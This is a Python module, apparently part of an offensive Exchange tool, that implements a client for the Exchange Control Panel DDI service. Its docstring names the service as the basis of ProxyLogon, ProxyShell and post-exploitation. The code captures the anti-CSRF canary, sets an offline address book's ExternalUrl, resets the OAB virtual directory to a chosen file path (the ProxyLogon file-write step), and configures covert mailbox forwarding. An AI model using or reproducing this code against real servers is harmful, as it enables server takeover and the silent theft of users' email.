"""ECP (Exchange Control Panel) DDI client.

The DDI service is a JSON-over-HTTP bridge to Exchange PowerShell cmdlets.
It is the primitive behind ProxyLogon, ProxyShell (role assignment) and
several post-exploitation actions such as configuring mailbox forwarding.
"""

from __future__ import annotations

import json
import re
from dataclasses import dataclass
from typing import Any
from urllib.parse import quote

from .core import UI, AccessDenied, ExDumperError, Target, get_ui
from .http import ExchangeSession, HttpResponse

JSON_DICT_TYPE = "JsonDictionaryOfanyType:#Microsoft.Exchange.Management.ControlPanel"
IDENTITY_TYPE = "Identity:ECP"

CANARY_RE = re.compile(r"msExchEcpCanary=([A-Za-z0-9\-_.]+)")
SID_RE = re.compile(r"S-1-5-21(?:-\d+){3,4}")


class ECPError(ExDumperError):
    def __init__(self, message: str, *, status: int = 0, payload: Any = None):
        super().__init__(message)
        self.status = status
        self.payload = payload


@dataclass
class ECPIdentity:
    display_name: str
    raw_identity: str
    type: str = IDENTITY_TYPE

    def to_dict(self) -> dict[str, str]:
        return {"__type": self.type, "DisplayName": self.display_name, "RawIdentity": self.raw_identity}


def parameters(**values: Any) -> dict[str, Any]:
    return {"__type": JSON_DICT_TYPE, **values}


class ECPClient:
    """Minimal, faithful ECP DDI client."""

    def __init__(
        self,
        session: ExchangeSession,
        target: Target,
        *,
        mailbox: str | None = None,
        ui: UI | None = None,
        canary: str | None = None,
    ) -> None:
        self.session = session
        self.target = target
        self.mailbox = mailbox
        self.ui = ui or get_ui()
        self.canary = canary or ""
        self.cookies: dict[str, str] = {}

    # -- session ---------------------------------------------------------
    def bootstrap(self) -> str:
        """Load the ECP landing page and capture the anti-CSRF canary."""
        for path in ("/ecp/", "/ecp/default.aspx"):
            response = self.session.get(self.target.url_for(path), allow_redirects=True)
            self._absorb(response)
            if self.canary:
                return self.canary
        return self.canary

    def _absorb(self, response: HttpResponse) -> None:
        for name, value in response.set_cookies().items():
            self.cookies[name] = value
            if name.lower() == "msexchecpcanary":
                self.canary = value
        if not self.canary:
            match = CANARY_RE.search(response.text)
            if match:
                self.canary = match.group(1)
        if not self.canary:
            jar = self.session.session.cookies.get_dict()
            if "msExchEcpCanary" in jar:
                self.canary = jar["msExchEcpCanary"]

    def set_canary(self, canary: str) -> None:
        self.canary = canary
        try:
            self.session.session.cookies.set("msExchEcpCanary", canary)
        except Exception:  # noqa: BLE001
            pass

    # -- DDI -------------------------------------------------------------
    def ddi_url(self, operation: str, schema: str, *, extra: str = "") -> str:
        query = f"schema={quote(schema)}"
        if self.canary:
            query += f"&msExchEcpCanary={quote(self.canary)}"
        if extra:
            query += f"&{extra}"
        return self.target.url_for(f"/ecp/DDI/DDIService.svc/{operation}?{query}")

    def call(
        self,
        operation: str,
        schema: str,
        payload: Any,
        *,
        extra_query: str = "",
        headers: dict[str, str] | None = None,
        timeout: float | None = None,
        raise_on_error: bool = True,
    ) -> dict[str, Any]:
        request_headers = {
            "Content-Type": "application/json; charset=utf-8",
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "X-Requested-With": "XMLHttpRequest",
            "Referer": self.target.url_for("/ecp/"),
        }
        if self.mailbox:
            request_headers.setdefault("msExchLogonMailbox", self.mailbox)
        if headers:
            request_headers.update(headers)

        response = self.session.post(
            self.ddi_url(operation, schema, extra=extra_query),
            data=json.dumps(payload).encode(),
            headers=request_headers,
            timeout=timeout,
        )
        self._absorb(response)
        if response.status in (401, 403):
            raise AccessDenied(
                f"ECP DDI {operation} denied (HTTP {response.status})",
                hint="the account needs an Exchange management role (e.g. Organization Management)",
            )
        if not response.ok:
            raise ECPError(f"ECP DDI {operation} failed with HTTP {response.status}", status=response.status)
        try:
            data = response.json()
        except ValueError as exc:
            raise ECPError("ECP returned non-JSON content", status=response.status, payload=response.text[:500]) from exc

        if raise_on_error:
            self._check_errors(data)
        return data

    @staticmethod
    def _check_errors(data: dict[str, Any]) -> None:
        body = data.get("d", data)
        errors = body.get("ErrorRecords") if isinstance(body, dict) else None
        if errors:
            message = "; ".join(str(e.get("Message") or e.get("LocalizedErrorMessage") or e) for e in errors)
            raise ECPError(f"ECP error: {message}", payload=data)

    # -- operations ------------------------------------------------------
    def get_list(self, schema: str, *, selected_view: str = "", vdir_type: str = "", extra: str | None = None) -> list[dict[str, Any]]:
        payload = {
            "filter": {
                "Parameters": parameters(
                    SelectedView=selected_view,
                    SelectedVDirType=vdir_type or "All",
                )
            },
            "sort": {},
        }
        data = self.call("GetList", schema, payload, extra_query=extra or "")
        body = data.get("d", data)
        output = body.get("Output") if isinstance(body, dict) else None
        if isinstance(output, list):
            return output
        if isinstance(output, dict):
            return [output]
        return []

    def get_object(self, schema: str, identity: ECPIdentity, *, extra: str = "") -> dict[str, Any]:
        payload = {"identity": identity.to_dict(), "properties": {"Parameters": parameters()}}
        data = self.call("GetObject", schema, payload, extra_query=extra)
        body = data.get("d", data)
        output = body.get("Output")
        return output if isinstance(output, dict) else {}

    def set_object(
        self,
        schema: str,
        identity: ECPIdentity,
        properties: dict[str, Any],
        *,
        extra: str = "",
        headers: dict[str, str] | None = None,
    ) -> dict[str, Any]:
        payload = {
            "identity": identity.to_dict(),
            "properties": {"Parameters": parameters(**properties)},
        }
        data = self.call("SetObject", schema, payload, extra_query=extra, headers=headers)
        return data.get("d", data)

    def new_object(self, schema: str, properties: dict[str, Any], *, extra: str = "") -> dict[str, Any]:
        payload = {"properties": {"Parameters": parameters(**properties)}}
        data = self.call("NewObject", schema, payload, extra_query=extra)
        return data.get("d", data)

    def remove_object(self, schema: str, identity: ECPIdentity, *, extra: str = "") -> dict[str, Any]:
        payload = {"identity": identity.to_dict()}
        data = self.call("RemoveObject", schema, payload, extra_query=extra)
        return data.get("d", data)

    # -- convenience -----------------------------------------------------
    def list_virtual_directories(self, vdir_type: str = "") -> list[dict[str, Any]]:
        return self.get_list("VirtualDirectory", vdir_type=vdir_type)

    def list_oab_virtual_directories(self) -> list[dict[str, Any]]:
        return [v for v in self.list_virtual_directories("OAB") if str(v.get("Identity", {}).get("DisplayName", "")).startswith("OAB")]

    def set_oab_external_url(self, oab_identity: dict[str, Any], url: str) -> dict[str, Any]:
        identity = ECPIdentity(
            display_name=str(oab_identity.get("DisplayName", "")),
            raw_identity=str(oab_identity.get("RawIdentity", "")),
        )
        return self.set_object(
            "OABVirtualDirectory",
            identity,
            {"ExternalUrl": url},
            extra=f"a=~{__import__('random').randint(1900000000, 2147483647)}",
            headers={"X-vDirObjectId": identity.raw_identity},
        )

    def reset_oab_virtual_directory(self, oab_identity: dict[str, Any], file_path: str) -> dict[str, Any]:
        identity = ECPIdentity(
            display_name=str(oab_identity.get("DisplayName", "")),
            raw_identity=str(oab_identity.get("RawIdentity", "")),
        )
        return self.set_object(
            "ResetOABVirtualDirectory",
            identity,
            {"FilePathName": file_path},
            extra=f"a=~{__import__('random').randint(1900000000, 2147483647)}",
            headers={"X-vDirObjectId": identity.raw_identity},
        )

    def set_mailbox_forwarding(self, identity: ECPIdentity, forward_to: str, keep_copy: bool = True) -> dict[str, Any]:
        """Configure ``Set-Mailbox`` forwarding through the ECP bridge."""
        return self.set_object(
            "Mailbox",
            identity,
            {
                "ForwardingSmtpAddress": f"smtp:{forward_to}" if forward_to and "@" in forward_to else forward_to,
                "DeliverToMailboxAndForward": keep_copy,
            },
        )

    @staticmethod
    def extract_sid(value: str) -> str:
        match = SID_RE.search(value or "")
        return match.group(0) if match else ""
